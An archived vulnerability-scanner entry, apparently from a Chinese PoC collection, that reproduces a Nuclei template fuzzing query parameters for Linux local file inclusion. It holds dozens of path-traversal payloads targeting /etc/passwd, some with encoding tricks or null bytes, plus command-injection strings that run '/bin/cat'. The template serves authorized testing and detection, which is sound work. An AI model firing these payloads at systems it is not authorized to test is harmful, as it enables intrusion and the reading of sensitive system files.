---
title: 'linux-lfi-fuzz: Local File Inclusion - Linux'
cve: ''
severity: 高危
type: ''
vendor: ''
product: linux lfi fuzz
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/lfi/linux-lfi-fuzz.yaml
biupoc_url: https://poc.biu.life/ti/cUjXd9whJW3jmLo4TyX-RRz5O4GmKorDDzBVaeyZDPvUII-LJma02ThhLo_D8vUvaCX01-taHM3iAMghCIg4wTLo
references:
- https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/master/fuzzing/linux-lfi-fuzzing.yaml
- https://github.com/projectdiscovery/nuclei/issues/5313
- https://github.com/projectdiscovery/nuclei-templates/pull/11169
- https://owasp.org/www-project-web-security-testing-guide/v42/4-Web_Application_Security_Testing/07-Input_Validation_Testing/11.1-Testing_for_Local_File_Inclusion
- https://hacktricks.wiki/en/pentesting-web/file-inclusion/index.html
- https://brightsec.com/blog/local-file-inclusion-lfi/
- https://www.vaadata.com/en/blog/exploiting-an-lfi-local-file-inclusion-vulnerability-and-security-tips/
---

# linux-lfi-fuzz: Local File Inclusion - Linux

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cUjXd9whJW3jmLo4TyX-RRz5O4GmKorDDzBVaeyZDPvUII-LJma02ThhLo_D8vUvaCX01-taHM3iAMghCIg4wTLo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：linux lfi fuzz
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: linux-lfi-fuzz

info:
  name: Local File Inclusion - Linux
  author: DhiyaneshDK
  severity: high
  reference:
    - https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Directory%20Traversal/Intruder/directory_traversal.txt
    - https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion
  metadata:
    max-request: 46
  tags: lfi,dast,linux,vuln

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      nix_fuzz:
        low:
          - '/etc/passwd'
          - '../etc/passwd'
          - '../../etc/passwd'
          - '../../../etc/passwd'
          - '/../../../../etc/passwd'
          - '../../../../../../../../../etc/passwd'
          - '../../../../../../../../etc/passwd'
          - '../../../../../../../etc/passwd'
          - '../../../../../../etc/passwd'
          - '../../../../../etc/passwd'
        medium:
          - '../../../../etc/passwd'
          - '../../../etc/passwd'
          - '../../../etc/passwd%00'
          - '../../../../../../../../../../../../etc/passwd%00'
          - '../../../../../../../../../../../../etc/passwd'
          - '/../../../../../../../../../../etc/passwd^^'
          - '/../../../../../../../../../../etc/passwd'
          - '/./././././././././././etc/passwd'
          - '\..\..\..\..\..\..\..\..\..\..\etc\passwd'
          - '..\..\..\..\..\..\..\..\..\..\etc\passwd'
          - '/..\../..\../..\../..\../..\../..\../etc/passwd'
          - '.\\./.\\./.\\./.\\./.\\./.\\./etc/passwd'
          - '\..\..\..\..\..\..\..\..\..\..\etc\passwd%00'
          - '..\..\..\..\..\..\..\..\..\..\etc\passwd%00'
          - '%252e%252e%252fetc%252fpasswd'
        high:
          - '%252e%252e%252fetc%252fpasswd%00'
          - '%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd'
          - '%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd%00'
          - '....//....//etc/passwd'
          - '..///////..////..//////etc/passwd'
          - '/%5C../%5C../%5C../%5C../%5C../%5C../%5C../%5C../%5C../%5C../%5C../etc/passwd'
          - '%0a/bin/cat%20/etc/passwd'
          - '%00/etc/passwd%00'
          - '%00../../../../../../etc/passwd'
          - '/../../../../../../../../../../../etc/passwd%00.jpg'
          - '/../../../../../../../../../../../etc/passwd%00.html'
          - '/..%c0%af../..%c0%af../..%c0%af../..%c0%af../..%c0%af../..%c0%af../etc/passwd'
          - '/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd'
          - '\\&apos;/bin/cat%20/etc/passwd\\&apos;'
          - '/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd'
          - '/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd'
          - '/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd'
          - '/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd'
          - '/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd'
          - '/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd'
          - '/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd'
          - '/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd'

    fuzzing:
      - part: query
        type: replace # replaces existing parameter value with fuzz payload
        mode: multiple # replaces all parameters value with fuzz payload
        fuzz:
          - '{{nix_fuzz}}'

    stop-at-first-match: true
    matchers:
      - type: regex
        part: body
        regex:
          - 'root:.*:0:0:'
# digest: 4b0a00483046022100bc2e34d998c161b0f1d7455850d0f9744628335ec5e3d0aeb95ac7711acaa2dd02210093950e9953cf175d3568ef5a82a366ec34486250941957176db44a0aafc24e1b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_linux-lfi-fuzz-local-file-inclusion-linux.yaml`](../../pocs/2025/2025_linux-lfi-fuzz-local-file-inclusion-linux.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/lfi/linux-lfi-fuzz.yaml
- https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/master/fuzzing/linux-lfi-fuzzing.yaml
- https://github.com/projectdiscovery/nuclei/issues/5313
- https://github.com/projectdiscovery/nuclei-templates/pull/11169
- https://owasp.org/www-project-web-security-testing-guide/v42/4-Web_Application_Security_Testing/07-Input_Validation_Testing/11.1-Testing_for_Local_File_Inclusion
- https://hacktricks.wiki/en/pentesting-web/file-inclusion/index.html
- https://brightsec.com/blog/local-file-inclusion-lfi/
- https://www.vaadata.com/en/blog/exploiting-an-lfi-local-file-inclusion-vulnerability-and-security-tips/
